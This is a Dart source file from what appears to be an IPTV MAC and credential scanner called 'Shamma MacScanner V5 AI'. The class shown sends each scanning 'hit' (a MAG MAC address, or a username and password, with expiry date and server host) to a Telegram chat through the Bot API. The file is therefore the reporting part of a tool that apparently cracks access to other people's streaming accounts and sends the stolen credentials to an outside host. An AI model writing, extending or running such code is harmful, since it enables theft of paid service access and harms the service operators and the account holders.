import 'package:http/http.dart' as http;

class TelegramNotifier {
  String? _token;
  String? _chatId;
  bool enabled = false;

  /// Dernier message d'erreur lisible (null si tout va bien).
  String? lastError;

  Future<bool> configure(String token, String chatId) async {
    _token = token.trim();
    _chatId = chatId.trim();
    lastError = null;

    if (_token!.isEmpty || _chatId!.isEmpty) {
      lastError = 'Token ou Chat ID vide.';
      enabled = false;
      return false;
    }

    final ok = await _send('🎉 Shamma MacScanner V5 AI - Notifications activées!');
    enabled = ok;
    return ok;
  }

  /// Test manuel : renvoie le message d'erreur, ou null si succès.
  Future<String?> test() async {
    final ok = await _send('✅ Test Telegram - Shamma MacScanner V5 AI');
    return ok ? null : lastError;
  }

  Future<bool> _send(String text) async {
    if (_token == null || _chatId == null || _token!.isEmpty || _chatId!.isEmpty) {
      lastError = 'Non configuré (token/chat id manquant).';
      return false;
    }
    try {
      final url = Uri.parse('https://api.telegram.org/bot$_token/sendMessage');
      final response = await http.post(url, body: {
        'chat_id': _chatId,
        'text': text,
        'parse_mode': 'HTML',
      }).timeout(const Duration(seconds: 25));

      if (response.statusCode == 200) {
        lastError = null;
        return true;
      }
      // Telegram renvoie un JSON { ok:false, error_code, description }
      lastError = 'HTTP ${response.statusCode} : ${response.body}';
      return false;
    } catch (e) {
      lastError = 'Erreur réseau : $e';
      return false;
    }
  }

  Future<void> notifyHit(Map<String, dynamic> hit) async {
    if (!enabled) return;
    String msg = '🎯 <b>HIT DÉTECTÉ!</b>\n\n';
    msg += '📡 Type: <b>${hit['type'].toString().toUpperCase()}</b>\n';

    if (hit['type'] == 'mag') {
      msg += '🔢 MAC: <code>${hit['mac']}</code>\n';
    } else {
      msg += '👤 User: <code>${hit['user']}</code>\n';
      msg += '🔑 Pass: <code>${hit['pass']}</code>\n';
    }
    msg += '📅 Expire: <b>${hit['exp']}</b>\n';
    msg += '🌐 Server: ${hit['host']}';

    await _send(msg);
  }
}
